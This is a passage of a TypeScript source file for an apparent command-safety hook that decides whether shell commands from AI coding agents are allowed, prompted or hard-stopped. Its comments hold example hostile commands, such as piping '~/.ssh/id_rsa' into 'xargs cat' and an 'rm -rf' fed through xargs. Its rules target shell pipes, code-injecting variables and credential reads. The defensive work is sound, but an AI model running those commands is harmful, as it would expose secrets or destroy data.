/**
 * Argument inspectors for commands that need deeper safety checking.
 *
 * Each inspector takes a parsed CommandInfo and EvalContext, and returns
 * an EvalResult. Inspectors may recurse via ctx.evaluate() for sub-commands
 * (find -exec, xargs), giving sub-commands the full evaluation pipeline.
 */

import type { CommandInfo } from "./parser.ts"
import { extractAllAssigns, extractCommandInfos, extractPipeTargets, extractRedirects, hidesCommand, readAst } from "./parser.ts"
import { injectsCode, maySetEnv } from "./injection.ts"
import type { EvalResult, EvalContext } from "./evaluate.ts"
import { checkGitCommand, gitRuns, NAMES_REPOSITORY, ranBeside } from "./git.ts"
import { DANGEROUS_ENV_VARS, PIPE_SHELLS } from "./safelist.ts"
import { checkFilePath, checkNamedFiles, XARGS_INPUT } from "./paths.ts"
import { parseApplyPatch, checkPatch } from "./patch.ts"
import { landingsIn, scopeOf, stopsAtFailure, type Scope } from "./places.ts"
import { unwrapCommand } from "./wrappers.ts"
import { expandTilde } from "./config.ts"
import { commandVariants, possibleValues, substitute } from "./values.ts"
import { functionNames } from "./functions.ts"
import { existsSync, lstatSync } from "fs"

export type Inspector = (cmdInfo: CommandInfo, ctx: EvalContext) => EvalResult

const allow = (reason: string): EvalResult => ({ decision: "allow", reason })
const prompt = (reason: string, message: string): EvalResult => ({ decision: "prompt", reason, message })
/** No opinion: Claude Code's own review decides, as for any command hall-pass does not know. */
const unknown = (name: string): EvalResult => ({ decision: "pass", reason: `unknown: ${name}`, form: true })

/** True for a word holding a value no check will read: a `$` left once values are filled in, or inside a `bash -c` script, whose values are never filled in. */
const opaque = (word: string, ctx: EvalContext): boolean =>
  word.includes("$") && (ctx.strictPlaceholders === true || ctx.nested === true)

/**
 * True when the command may get other words than the ones judged. The parser
 * keeps each of these whole: a brace list (`{-j,~/.ssh/config}`), a wildcard
 * that could match a file named like an option, a variable's value that splits
 * into one (`5 -j x`, `-j x`), an empty value, which the shell drops so the
 * next word takes its place, and any value once the line changes IFS. Every
 * rule below that tells one form of a command from another asks this first.
 */
const wordsMayChange = (words: string[], ctx: EvalContext): boolean =>
  !ctx.scope.splitsOnSpaces || words.some((word) =>
    /\{[^]*(?:,|\.\.)/.test(word.replace(/#\{[a-z_@][\w-]*\}/g, "")) || /^(?:-[^]*)?[*?[]/.test(word) || /\s-|^-\S*\s|^\s*$/.test(word))

/**
 * A command that is safe but for one file it reads or writes: allowed unless
 * that file is protected, from every directory the line could be in. A path
 * nobody can place is unknown; one held in a variable is judged by each value
 * the variable could hold (evaluateWithValues in decide.ts). A name with a
 * space in it is judged whole and in pieces, since an unquoted variable
 * reaches the command as the pieces.
 */
function touches(name: string, path: string, operation: "read" | "write", ctx: EvalContext): EvalResult {
  for (const piece of /\s/.test(path) ? path.split(/\s+/).filter(Boolean) : []) {
    const result = touches(name, piece, operation, ctx)
    if (result.decision !== "allow") return result
  }
  if (/^[^/]*:\/\//.test(path)) return unknown(name)
  const landings = landingsIn(path, ctx.scope)
  if (!landings) return /^[^$]*(?:\$\w+[^$]*)+$/.test(path) && !opaque(path, ctx) ? allow(`${name}: a file held in a variable`) : unknown(name)
  for (const landing of landings) {
    const decision = checkFilePath(landing, operation, ctx.config, ctx.scope)
    if (!decision.allowed) return { decision: "prompt", reason: `path-blocked: ${name} ${decision.reason}`, message: `"${name}" targets ${decision.reason}`, hard: true }
  }
  return allow(`${name}: ${operation}s an unprotected file`)
}

/** The command a wrapper runs, reading the wrapper's own input. */
export function named(words: string[], assigns: CommandInfo["assigns"], outer: CommandInfo): CommandInfo {
  const name = words[0]!.split("/").pop()!
  return { name, args: [name, ...words.slice(1)], assigns, program: true, ...(words[0] !== name && { path: words[0]! }), ...(outer.stdinFromPipe && { stdinFromPipe: true }), ...(outer.stdin !== undefined && { stdin: outer.stdin }), ...(outer.fetched && { fetched: true }), ...(outer.pipedText !== undefined && { pipedText: outer.pipedText }) }
}

/** Severity order: a hard stop, a judgment call, an unknown command, a nudge, an allow. */
const RANK = (r: EvalResult): number => (r.decision === "prompt" ? (r.hard ? 4 : 3) : r.decision === "pass" ? 2 : r.decision === "feedback" ? 1 : 0)
const worst = (results: EvalResult[], otherwise: EvalResult): EvalResult => results.reduce((a, b) => (RANK(b) > RANK(a) ? b : a), otherwise)

/** A script inside a command (bash -c, eval, git rebase --exec), judged by every rule the line itself gets; null when it does not parse. */
function judgeScript(script: string, ctx: EvalContext, safe: EvalResult, args: string[] = []): EvalResult | null {
  // Scripts inside scripts, each with many values, could outlast the hook's time limit, and then the line would run unjudged.
  if (--ctx.scripts.left < 0) return { decision: "prompt", reason: "too many scripts in one line", message: "This line holds more scripts than hall-pass can read", hard: true }
  const proc = Bun.spawnSync([ctx.shfmtBin, "-ln", "bash", "--tojson"], { stdin: Buffer.from(script) })
  if (proc.exitCode !== 0) return null
  let ast: unknown
  try { ast = readAst(proc.stdout.toString()) } catch { return null }
  const commands = extractCommandInfos(ast)
  const values = possibleValues(ast, { args })
  const inner = ctx.within(scopeOf(ctx.scope, ast, commands, script), commands)
  inner.allWorked = ctx.allWorked && stopsAtFailure(ast)
  inner.functions = new Set([...ctx.functions, ...functionNames(ast)])
  const results: EvalResult[] = []
  const assigns = extractAllAssigns(ast)
  if (maySetEnv(script, commands, assigns)) ctx.startupFile.maySet = true
  if (hidesCommand(ast, script, assigns)) results.push({ decision: "pass", reason: "unknown: a command hidden in a pattern or an index" })
  for (const redirect of extractRedirects(ast).filter((r) => !r.kind)) {
    const decision = [redirect.path, ...substitute(redirect.path, values)].map((path) => checkNamedFiles(path, redirect.op, ctx.config, inner.scope)).find((d) => !d.allowed)
    if (decision) results.push({ decision: "prompt", reason: `redirect-blocked: ${decision.reason}`, message: `Redirect targets ${decision.reason}`, hard: true })
  }
  for (const target of extractPipeTargets(ast)) {
    if (PIPE_SHELLS.has(target.name) && !ignoresPipedInput(target, inner.scope)) results.push({ decision: "prompt", reason: `pipe to ${target.name}`, message: `Piping into "${target.name}" executes arbitrary piped content as code`, hard: true })
  }
  for (const { name, value } of assigns) {
    if (injectsCode(name, value)) results.push({ decision: "prompt", reason: `dangerous env: ${name}`, message: `Sets dangerous variable "${name}"`, hard: true })
  }
  for (const command of commands) {
    const before = ctx.ranInside.length
    results.push(inner.evaluate(command))
    // As on the line itself (decide.ts), a value a variable could hold only adds a hard stop.
    const variants = commandVariants(command, values)
    results.push(...variants.map((variant) => inner.evaluate(variant)).filter((r) => r.decision === "prompt" && r.hard))
    inner.earlier = [...inner.earlier, [command.args, ...variants.map((v) => v.args)], ...ranBeside(ctx.ranInside.slice(before), [command.args])]
  }
  return worst(results, safe)
}

/** The script of `npx -c`, judged as `bash -c` is. */
function npmScript({ name, args }: CommandInfo, from: number, ctx: EvalContext): EvalResult {
  // npx hands every word from the package's name on to the package.
  const takesValue = /^(?:-p|--package|-w|--workspace|--registry|--cache|--userconfig|-c|--call)$/
  const end = args.findIndex((a, i) => i >= from && (a === "--" || (name === "npx" && !a.startsWith("-") && !takesValue.test(args[i - 1]!))))
  const at = args.findIndex((a, i) => i >= from && (end < 0 || i < end) && /^(?:-c|--call)(?:=|$)/.test(a))
  if (at < 0) return allow(`${name}: safe`)
  const script = args[at]!.includes("=") ? args[at]!.slice(args[at]!.indexOf("=") + 1) : args[at + 1] ?? ""
  return judgeScript(script, ctx, allow(`${name}: script is safe`)) ?? prompt(`${name}: -c script parse failed`, `Could not parse the "${name} -c" script`)
}

/** AXe commands that read or touch one device's screen. */
const AXE_SCREEN_COMMANDS = new Set([
  "describe-ui", "displays", "screenshot",
  "tap", "swipe", "type", "touch", "gesture", "drag", "draw", "slider", "key", "key-combo", "key-sequence", "button",
])

/**
 * True when a device id is a simulator on this Mac, by the folder the
 * simulator keeps for it. Its shape proves nothing: a connected iPhone has an
 * id of the same shape, and AXe accepts it.
 */
function isSimulator(udid: string): boolean {
  return /^[0-9A-F]{8}(?:-[0-9A-F]{4}){3}-[0-9A-F]{12}$/i.test(udid) &&
    existsSync(expandTilde(`~/Library/Developer/CoreSimulator/Devices/${udid.toUpperCase()}`))
}

/** tmux commands that print and change nothing, by full name and alias. */
const TMUX_READS = new Set([
  "capture-pane", "capturep", "display-message", "display",
  "list-sessions", "ls", "list-windows", "lsw", "list-panes", "lsp", "list-clients", "lsc",
  "list-buffers", "lsb", "list-commands", "lscm", "list-keys", "lsk",
])
/** Those that print only with -p; without it they fill a paste buffer or a status line. */
const TMUX_NEEDS_PRINT = new Set(["capture-pane", "capturep", "display-message", "display"])

/** xargs flags that take a value, attached (`-I{}`) or as the next argument (BSD and GNU). */
const XARGS_VALUE_FLAGS = new Set(["I", "J", "L", "n", "P", "d", "s", "a", "R", "E", "S"])

/**
 * Split `xargs [flags] command [args...]` into the command and how the input
 * reaches it: `replace` (-I, -i, --replace) is text replaced wherever it
 * appears, `replaceWhole` (-J) an argument replaced when it is exactly that
 * text; with neither, the input is appended. Short flags are read the way
 * getopt reads them, so a cluster like `-0I{}` is `-0` and `-I {}`. Null
 * when no command is named.
 */
function parseXargs(args: string[]): { command: string[]; replace?: string; replaceWhole?: string } | null {
  let replace: string | undefined
  let replaceWhole: string | undefined
  for (let i = 1; i < args.length; i++) {
    const arg = args[i]!
    if (arg === "--") return args.length > i + 1 ? { command: args.slice(i + 1), replace, replaceWhole } : null
    if (arg.startsWith("--")) {
      if (arg === "--replace") replace = "{}"
      else if (arg.startsWith("--replace=")) replace = arg.slice("--replace=".length)
      else if (/^--(?:arg-file|delimiter|max-args|max-chars|max-procs|process-slot-var)$/.test(arg)) i++
      continue
    }
    if (!arg.startsWith("-") || arg === "-") return { command: args.slice(i), replace, replaceWhole }
    for (let j = 1; j < arg.length; j++) {
      const flag = arg[j]!
      // GNU -i, -e and -l take an optional value, attached only.
      if (flag === "i") { replace = arg.slice(j + 1) || "{}"; break }
      if (flag === "e" || flag === "l") break
      if (!XARGS_VALUE_FLAGS.has(flag)) continue
      const value = j + 1 < arg.length ? arg.slice(j + 1) : args[++i] ?? ""
      if (flag === "I") replace = value
      else if (flag === "J") replaceWhole = value
      break
    }
  }
  return null
}

/**
 * The words of the command a line finally runs, past `env` (its flags and
 * assignments) and the transparent wrappers (nohup, nice, timeout, ...), so
 * `xargs -I{} env {}` runs whatever the input names.
 */
function innerWords(words: string[]): string[] {
  for (;;) {
    const name = words[0]!.split("/").pop()!
    if (name === "env") {
      let i = 1
      while (i < words.length && (words[i]!.startsWith("-") || words[i]!.includes("="))) {
        if (words[i] === "-u" || words[i] === "--unset") i++
        i++
      }
      if (i >= words.length) return words
      words = words.slice(i)
      continue
    }
    const cmdInfo: CommandInfo = { name, args: [name, ...words.slice(1)], assigns: [] }
    const inner = unwrapCommand(cmdInfo)
    if (inner === cmdInfo) return words
    words = inner.args
  }
}

/** An account as `--account` names it: a shorthand, sign-in address, email or user id, with nothing the shell would expand. */
const OP_ACCOUNT = /^[A-Za-z0-9._@+-]+$/

/** `op` flags that change nothing about what a read returns or where it goes. */
const OP_PLAIN_FLAGS = new Set(["--no-color", "--cache", "--iso-timestamps"])

/**
 * The reference of `op [global flags] read [flags] <reference>`, or null when
 * the words are anything else. Only `--account` (with a plain account name,
 * `--account x` or `--account=x`), `-n`/`--no-newline` after `read`, and the
 * flags in OP_PLAIN_FLAGS may appear; `--out-file`/`-o`, `--file-mode`,
 * `--force`, a merged cluster like `-no`, `--`, any other flag and a second
 * reference all make it null, so the read keeps its prompt.
 */
function opRead(args: string[]): string | null {
  let read = false
  const positionals: string[] = []
  for (let i = 1; i < args.length; i++) {
    const arg = args[i]!
    if (arg === "--account" || arg.startsWith("--account=")) {
      const account = arg === "--account" ? args[++i] : arg.slice("--account=".length)
      if (account === undefined || !OP_ACCOUNT.test(account)) return null
      continue
    }
    if (OP_PLAIN_FLAGS.has(arg)) continue
    if (read && (arg === "-n" || arg === "--no-newline")) continue
    if (arg.startsWith("-")) return null
    if (!read) {
      if (arg !== "read") return null
      read = true
      continue
    }
    positionals.push(arg)
  }
  return read && positionals.length === 1 ? positionals[0]! : null
}

/** Global `op` flags that take a value, as `--flag value` or `--flag=value`. */
const OP_GLOBAL_VALUE_FLAGS = new Set(["--account", "--config", "--encoding", "--format", "--session"])

/** Global `op` flags that take no value. */
const OP_GLOBAL_PLAIN_FLAGS = new Set([...OP_PLAIN_FLAGS, "--debug", "--version", "-v"])

/** Flags that send a command to another account or session, where a listed vault name can be another vault. */
const OP_ACCOUNT_FLAGS = ["--account", "--config", "--session"]

/** Nouns and verbs that change a vault's contents: a judgment call, not a read. */
const OP_WRITE_NOUNS = new Set(["item", "document", "vault", "user", "group"])
const OP_WRITE_VERBS = new Set(["create", "edit", "delete", "move"])

/** Nouns whose command is two words (`op item get`); `op read`, `op run` and `op inject` are one. */
const OP_TWO_WORD_NOUNS = new Set(["item", "document", "vault", "user", "group", "account", "connect", "events-api", "plugin", "service-account"])

/** Nouns whose `list`/`ls`/`get` return names and settings, never a secret. */
const OP_META_NOUNS = new Set(["account", "vault", "user", "group", "connect", "events-api"])

/** The name of a flag as written, without an `=value`. */
const flagName = (arg: string): string => arg.startsWith("--") && arg.includes("=") ? arg.slice(0, arg.indexOf("=")) : arg

/**
 * The first three words of an `op` command that are not flags (its noun,
 * verb, and the word after; fewer when a flag hall-pass does not know comes
 * after the verb), or null when a flag before the verb is one hall-pass
 * does not know, a known flag is missing its value, or `--`
 * appears: then a flag's value could be standing where the command seems
 * to be (`op --config whoami read …` runs `read`, not `whoami`).
 */
function opCommandWords(args: string[]): string[] | null {
  const words: string[] = []
  for (let i = 1; i < args.length && words.length < 3; i++) {
    const arg = args[i]!
    if (!arg.startsWith("-")) { words.push(arg); continue }
    const name = flagName(arg)
    if (OP_GLOBAL_VALUE_FLAGS.has(name)) {
      if (arg === name && ++i >= args.length) return null
      continue
    }
    if (OP_GLOBAL_PLAIN_FLAGS.has(arg)) continue
    // Past the noun and verb, a command's own flags no longer decide which
    // command runs; before them, an unknown flag could be hiding it.
    return words.length >= 2 ? words : null
  }
  return words
}

/** `op item get` flags that take a value, and those that take none. */
const OP_ITEM_GET_VALUE_FLAGS = new Set([...OP_GLOBAL_VALUE_FLAGS, "--vault", "--fields"])
const OP_ITEM_GET_PLAIN_FLAGS = new Set([...OP_GLOBAL_PLAIN_FLAGS, "--reveal", "--otp", "--include-archive"])

/**
 * The vault and item of `op item get <item> --vault <vault>`, or null when
 * the words are anything else: a flag hall-pass does not know, no vault or
 * two, no item or two, an item read from input (`-`), a share link (`://`),
 * or `--`.
 */
function opItemGet(args: string[]): { vault: string; item: string } | null {
  const positionals: string[] = []
  const vaults: string[] = []
  for (let i = 1; i < args.length; i++) {
    const arg = args[i]!
    if (!arg.startsWith("-") || arg === "-") { positionals.push(arg); continue }
    const name = flagName(arg)
    if (OP_ITEM_GET_VALUE_FLAGS.has(name)) {
      const value = arg === name ? args[++i] : arg.slice(name.length + 1)
      if (value === undefined) return null
      if (name === "--vault") vaults.push(value)
      continue
    }
    if (OP_ITEM_GET_PLAIN_FLAGS.has(arg)) continue
    return null
  }
  if (positionals.length !== 3 || positionals[0] !== "item" || positionals[1] !== "get" || vaults.length !== 1) return null
  const item = positionals[2]!
  if (item === "-" || item.includes("://")) return null
  return { vault: vaults[0]!, item }
}

/** ASCII-only lower case: a non-ASCII letter never folds into an ASCII one. */
const asciiLower = (s: string): string => s.replace(/[A-Z]/g, (c) => String.fromCharCode(c.charCodeAt(0) + 32))

/** True when `vault` is written out (no variable) and listed in `[op] readable_vaults`, in any case. */
function vaultListed(vault: string, listed: string[]): boolean {
  if (!/^[A-Za-z0-9 ._-]+$/.test(vault)) return false
  return listed.some((v) => asciiLower(v) === asciiLower(vault))
}

/** The vault an `op://<vault>/<item>/…` address names, or null when it is not one written out. */
function referenceVault(reference: string): string | null {
  if (!reference.startsWith("op://") || reference.includes("$")) return null
  const rest = reference.slice("op://".length)
  const slash = rest.indexOf("/")
  return slash > 0 ? rest.slice(0, slash) : null
}

/**
 * True when the command could reach another account or session than the
 * default: an account, config or session flag, or an `OP_` variable set in
 * front of it (`OP_ACCOUNT=x op read …`, `env OP_ACCOUNT=x op read …`).
 * An `OP_` variable exported earlier on the line or inherited by the
 * session is not seen: shfmt gives `export` as a declaration, not a
 * command, and an inherited one is the user's own setup. fleet's op
 * wrapper reads a listed-vault address with its service account either way.
 */
function opElsewhere(cmdInfo: CommandInfo): boolean {
  if (cmdInfo.assigns.some((a) => a.name.startsWith("OP_"))) return true
  return cmdInfo.args.some((a) => OP_ACCOUNT_FLAGS.includes(flagName(a)))
}

/**
 * Characters the shell expands into other words: a brace list, a glob or
 * an unquoted variable or command substitution (`{Key,--vault=Personal}`,
 * `*`, `--fields $F`) can turn one word hall-pass reads as an item or a
 * flag's value into a second `--vault` or `--account` flag. A `?` is allowed in an
 * address, where every word it could match still starts with `op://`.
 */
function opExpands(args: string[]): boolean {
  return args.some((a) => /[{}*[\]~$`]/.test(a) || (a.includes("?") && !a.startsWith("op://")))
}

/**
 * `op [noun [verb]] --help`: help text only, every other word a plain word. A
 * variable among them is judged by each value it could hold (evaluateWithValues
 * in decide.ts): `op $c --help` with `run -- x` in c runs x, so a value that
 * could split into a flag is not a plain word.
 */
function opHelp(args: string[], ctx: EvalContext): boolean {
  const rest = args.slice(1)
  const help = rest.filter((a) => a === "-h" || a === "--help")
  return help.length === 1 && !wordsMayChange(rest, ctx) && rest.every((a) => a === help[0] || !(a.startsWith("-") || a.includes("$(") || opaque(a, ctx) || a.includes("--")))
}

/** pkill and killall: a judgment call, unless the words only list signals or ask for help. */
function killByPattern(cmdInfo: CommandInfo): EvalResult {
  const rest = cmdInfo.args.slice(1)
  if (rest.length > 0 && rest.every((a) => ["-l", "--list", "-V", "--version", "-h", "--help"].includes(a))) {
    return allow(`${cmdInfo.name}: lists only`)
  }
  return prompt(`${cmdInfo.name}: kills by pattern`, `"${cmdInfo.name}" stops every process that matches, including ones other sessions started; kill the pid you started instead`)
}

export const INSPECTORS: Record<string, Inspector> = {
  // -- Version control --

  git: (cmdInfo, ctx) => {
    // Judged from every folder the line could stand in; GIT_DIR could name any repository.
    const elsewhere = ctx.gitMoved === true || cmdInfo.assigns.some((a) => NAMES_REPOSITORY.test(a.name))
    const places = elsewhere ? [undefined] : ctx.scope.places ?? [undefined]
    const results = places.map((cwd): EvalResult => {
      const decision = checkGitCommand(cmdInfo.args, ctx.protectedBranches, ctx.safeSubcommands, { cwd, earlier: ctx.earlier, allWorked: ctx.allWorked, stays: ctx.scope.repositoriesStay, grouped: ctx.scope.groupedPatterns }, ctx.strictPlaceholders)
      if (decision.safe) return allow("git: safe")
      return { decision: "prompt", reason: decision.reason, message: decision.message, hard: decision.hard, unreadable: decision.unreadable }
    })
    ctx.ranInside.push([["true"], cmdInfo.args])
    const runs = gitRuns(cmdInfo.args)
    for (const script of runs.scripts) results.push(judgeScript(script, ctx, allow("git: safe")) ?? prompt("git: --exec script", "git rebase --exec runs a script hall-pass cannot parse"))
    if (runs.command) results.push(ctx.evaluate({ name: runs.command[0]!, args: runs.command, assigns: [] }))
    return worst(results, allow("git: safe"))
  },

  // -- Commands that proxy other commands --

  // The command xargs runs is judged with the words xargs gives it at run
  // time, which come from its input: appended after the last argument, or,
  // with -I/-i/--replace, put wherever the replacement text appears, and with
  // -J, in place of the argument that is exactly it. That input stands in the
  // words as XARGS_INPUT, a value nobody can read, so `echo /Users/x | xargs
  // rm -rf /tmp/foo` is judged as the rm it runs, not as `rm -rf /tmp/foo`.
  // A file command reading the input stays allowed (`find … | xargs wc -l`):
  // the path check leaves XARGS_INPUT out of its unreadable-variable test.
  xargs: (cmdInfo, ctx) => {
    const parsed = parseXargs(cmdInfo.args)
    // No command specified — xargs defaults to echo, which is safe
    if (!parsed) return allow("xargs: defaults to echo")
    const { command, replace, replaceWhole } = parsed
    let subArgs: string[]
    if (replace !== undefined) {
      subArgs = replace === "" ? command : command.map((a) => a.split(replace).join(XARGS_INPUT))
    } else if (replaceWhole !== undefined) {
      subArgs = command.map((a) => a === replaceWhole ? XARGS_INPUT : a)
    } else {
      subArgs = [...command, XARGS_INPUT]
    }
    if (innerWords(subArgs)[0]!.includes(XARGS_INPUT)) {
      return prompt("xargs: command from its input", `"xargs" takes the name of the command it runs from its input`)
    }
    const name = command[0]!.split("/").pop()!
    // The process ids arrive on stdin, usually from pgrep, ps or lsof: a
    // kill by pattern, like pkill. `kill $(cat app.pid)` names its own.
    if (name === "kill") {
      return prompt("xargs kill: kills the processes piped in", `"xargs kill" stops whichever processes the input names, usually found by a pattern`)
    }
    const run = (words: string[]) => ctx.evaluate({ ...named([command[0]!, ...words.slice(1)], [], { name, args: [], assigns: [] }), ...(cmdInfo.fetched && { fetched: true as const }) })
    // `echo ~/.ssh/id_rsa | xargs cat` spells its input out: a hard stop on those words counts.
    const text = cmdInfo.pipedText ?? cmdInfo.stdin
    const inputs = text === undefined ? [] : [text.split(/\s+/).filter(Boolean), ...(subArgs.at(-1) === XARGS_INPUT ? [] : text.split("\n").map((line) => [line.trim()]))]
    const spelled = inputs.map((words) => run(subArgs.flatMap((a) => (a === XARGS_INPUT ? words : [a.split(XARGS_INPUT).join(words[0] ?? "")]))))
    return spelled.find((r) => r.decision === "prompt" && r.hard) ?? run(subArgs)
  },

  // What trap runs later is judged now; without a hard stop in it, trap stays a command hall-pass does not know.
  trap: (cmdInfo, ctx) => {
    const judged = judgeScript(cmdInfo.args.find((a, i) => i > 0 && a !== "--") ?? "", ctx, allow("trap: safe"))
    return judged?.decision === "prompt" && judged.hard ? judged : { decision: "pass", reason: "unknown: trap" }
  },

  source: () => {
    // source/. executes arbitrary scripts — always prompt
    return prompt("source: executes arbitrary scripts", `"source" executes an external script`)
  },

  // Codex's file-edit primitive, reached through the shell as
  // `apply_patch <<'EOF' … EOF`. The patch is the heredoc; judge it with the
  // same path-protection and secret scan the apply_patch tool gets (patch.ts).
  apply_patch: (cmdInfo, ctx) => {
    if (cmdInfo.stdin === undefined) {
      return prompt("apply_patch: patch not visible", `"apply_patch" reads a patch that is not in the command`)
    }
    const files = parseApplyPatch(cmdInfo.stdin)
    if (files === null) {
      return prompt("apply_patch: no patch in heredoc", `"apply_patch" heredoc has no *** Begin Patch marker`)
    }
    const check = checkPatch(files, ctx.config)
    if (!check.ok) return { decision: "prompt", reason: `apply_patch ${check.reason}`, message: check.message, hard: true }
    return allow(`apply_patch: ${files.length} file(s) allowed`)
  },

  eval: (cmdInfo, ctx) => {
    const args = cmdInfo.args
    if (args.length === 1) return allow("eval: no args")
    // metamax's landing eval runs the assignments its tracked landing.ts
    // prints, as recognized on the line (metamax-scripts.ts).
    if (cmdInfo.landingEval) return allow("eval: metamax landing variables")
    // eval concatenates all args and re-parses — parse with shfmt
    const script = args.slice(1).join(" ")
    // eval runs in this shell: its cds and TMPDIR writes add to the line's.
    return judgeScript(script, ctx, allow("eval: all commands safe")) ?? prompt("eval: script parse failed", `Could not parse "eval" script`)
  },

  exec: (cmdInfo, ctx) => {
    const args = cmdInfo.args
    if (args.length === 1) return allow("exec: no args")
    // exec [-cl] [-a name] command [args...]
    for (let i = 1; i < args.length; i++) {
      const arg = args[i]!
      if (["-c", "-l", "-cl", "-lc", "--"].includes(arg)) continue
      if (arg === "-a") { i++; continue }
      // First non-flag arg is the command to run
      const subArgs = args.slice(i)
      const subCmd: CommandInfo = named(subArgs, cmdInfo.assigns, cmdInfo)
      return ctx.evaluate(subCmd)
    }
    return allow("exec: no command found")
  },

  sh: (cmdInfo, ctx) => shellInspector(cmdInfo, ctx),
  bash: (cmdInfo, ctx) => shellInspector(cmdInfo, ctx),
  zsh: (cmdInfo, ctx) => shellInspector(cmdInfo, ctx),
  dash: (cmdInfo, ctx) => otherShell(cmdInfo, ctx),
  ksh: (cmdInfo, ctx) => otherShell(cmdInfo, ctx),

  env: (cmdInfo, ctx) => {
    const args = cmdInfo.args
    // bare `env` prints environment — safe
    if (args.length === 1) return allow("env: prints environment")

    // The variables env sets reach the command it runs as its own
    // assignments, so `env OP_ACCOUNT=x op read …` is judged like
    // `OP_ACCOUNT=x op read …`.
    //
    // Any other flag is a judgment call: `-S` runs a command from a string,
    // `-C` moves it to another directory, `-P` finds it on another path, and
    // hall-pass does not follow any of them. When the words mention `op`, it
    // is a hard stop like every 1Password read hall-pass cannot follow.
    const assigns: CommandInfo["assigns"] = []
    let afterDashes = false
    for (let i = 1; i < args.length; i++) {
      const arg = args[i]!
      if (!afterDashes && arg.startsWith("-")) {
        if (arg === "-i" || arg === "--ignore-environment" || arg === "-0" || arg === "--null") continue
        if (arg === "-u" || arg === "--unset") { i++; continue }
        if (arg.startsWith("-u") || arg.startsWith("--unset=")) continue
        // `--` ends the flags; assignments and then the command follow.
        if (arg === "--") { afterDashes = true; continue }
        const split = arg.match(/^(?:-S|--split-string=?)([^]*)$/)
        if (split) {
          const inside = judgeScript([split[1] || args[++i] || "", ...args.slice(i + 1)].join(" "), ctx, allow("env: safe"))
          if (inside?.decision === "prompt" && inside.hard) return inside
        }
        const mentionsOp = args.some((a) => a.includes("op://") || /(^|[\s"'/=;&|(])op([\s"';&|)]|$)/.test(a))
        return { decision: "prompt", reason: `env: ${arg}`, message: `"env ${arg}" runs a command hall-pass does not follow`, hard: mentionsOp }
      }

      // VAR=val assignment — check for dangerous vars
      if (/^[A-Za-z_][A-Za-z0-9_]*=/.test(arg)) {
        const varName = arg.split("=")[0]!
        if (DANGEROUS_ENV_VARS.has(varName) || injectsCode(varName, arg.slice(varName.length + 1))) {
          return { decision: "prompt", reason: `env: dangerous var ${varName}`, message: `Sets dangerous variable "${varName}"`, hard: injectsCode(varName, arg.slice(varName.length + 1)) }
        }
        assigns.push({ name: varName, value: arg.slice(varName.length + 1) })
        continue
      }

      // First non-flag, non-assignment arg is the command
      const subArgs = args.slice(i)
      const subCmd: CommandInfo = named(subArgs, assigns, cmdInfo)
      return ctx.evaluate(subCmd)
    }

    return allow("env: no command")
  },

  command: (cmdInfo, ctx) => {
    const args = cmdInfo.args
    if (args.length === 1) return allow("command: no args")

    for (let i = 1; i < args.length; i++) {
      const arg = args[i]!
      // command -v / -V just prints command info (like which)
      if (arg === "-v" || arg === "-V") return allow("command: lookup")
      if (arg === "-p") continue // use default PATH
      if (arg === "--" && i + 1 < args.length) i++

      // First non-flag arg is the command to run
      const subArgs = args.slice(i)
      const subCmd: CommandInfo = named(subArgs, cmdInfo.assigns, cmdInfo)
      return ctx.evaluate(subCmd)
    }

    return allow("command: no command found")
  },

  // -- Commands with dangerous flag variants --

  perl: (cmdInfo) => {
    if (hasInlineCode(cmdInfo.args, PERL_INLINE))
      return prompt("perl: inline code", "Perl -e runs arbitrary inline code")
    if (runsStdinProgram(cmdInfo, PERL_INLINE))
      return prompt("perl: program from stdin", "Perl is running a program supplied on standard input")
    return allow("perl: script runner")
  },

  ruby: (cmdInfo) => {
    if (hasInlineCode(cmdInfo.args, RUBY_INLINE))
      return prompt("ruby: inline code", "Ruby -e runs arbitrary inline code")
    if (runsStdinProgram(cmdInfo, RUBY_INLINE))
      return prompt("ruby: program from stdin", "Ruby is running a program supplied on standard input")
    return allow("ruby: script runner")
  },


  find: (cmdInfo, ctx) => {
    const args = cmdInfo.args
    // find is safe UNLESS it uses -exec, -execdir, -delete, or -ok
    const results: EvalResult[] = []
    for (let i = 0; i < args.length; i++) {
      const arg = args[i]!

      // -delete and -ok always prompt; a hard stop in the same find still wins
      if (arg === "-delete") results.push(prompt("find: -delete", `"find -delete" permanently removes matched files`))
      if (arg === "-ok" || arg === "-okdir") results.push(prompt(`find: ${arg}`, `"find ${arg}" executes a command on matched files`))

      if (/^-(?:exec|ok)(?:dir)?$/.test(arg)) {
        // Extract sub-command: everything from next arg up to ; or +
        const subArgs: string[] = []
        for (let j = i + 1; j < args.length; j++) {
          if (args[j] === ";" || args[j] === "+") {
            i = j // skip past terminator
            break
          }
          subArgs.push(args[j]!)
        }
        if (subArgs.length === 0) { results.push(prompt("find: empty -exec", `"find -exec" with no command specified`)); continue }
        // find pastes each name into a shell's script, as xargs does.
        const pastes = PIPE_SHELLS.has(subArgs[0]!.split("/").pop()!)
        const subCmd = named(pastes ? subArgs.map((a) => a.split("{}").join(XARGS_INPUT)) : subArgs, [], { name: "find", args: [], assigns: [] })
        // -execdir runs the command in each match's directory: a relative path has no one place.
        const runner = arg.endsWith("dir") ? ctx.within({ ...ctx.scope, places: null }) : ctx
        results.push(runner.evaluate(subCmd))
      }
    }
    return worst(results, allow("find: safe"))
  },

  // fd only searches, unless -x, -X, --exec or --exec-batch runs a command on
  // what it finds. Any x in a short cluster counts (`-Hx`, and `-tx` too,
  // which only names a file type), so no list of fd's options is needed. So
  // does a word that could turn into one: `$V`, `{-x,rm}`, `*` or `--ex*`
  // beside a file of that name, xargs's input.
  fd: (cmdInfo) => {
    const runs = cmdInfo.args.slice(1).some((a) =>
      /^-[^-]*[xX]/.test(a) || a.startsWith("--exe") || /^[$`{*?[]|^-.*[$`{*?[]/.test(a) || a.includes(XARGS_INPUT))
    return runs ? { decision: "pass", reason: "unknown: fd" } : allow("fd: search")
  },

  // man runs whatever -P names, and prints any file given as a path.
  man: (cmdInfo, ctx) => {
    const pagers = new Set(["MANPAGER", "PAGER"])
    if (!ctx.scope.pagerTrusted) return unknown("man")
    if (cmdInfo.assigns.some((a) => a.name !== "MANWIDTH" && !(pagers.has(a.name) && a.value === "cat"))) return unknown("man")
    const rest = cmdInfo.args.slice(1)
    const plain = rest.every((a, i) => /^-[afkwh]+$/.test(a) || (a === "-P" && rest[i + 1] === "cat") || /^[\w][\w.+:@-]*$/.test(a))
    return plain ? allow("man: page") : unknown("man")
  },

  simctl: (cmdInfo, ctx) => {
    if (wordsMayChange(cmdInfo.args, ctx)) return unknown("simctl")
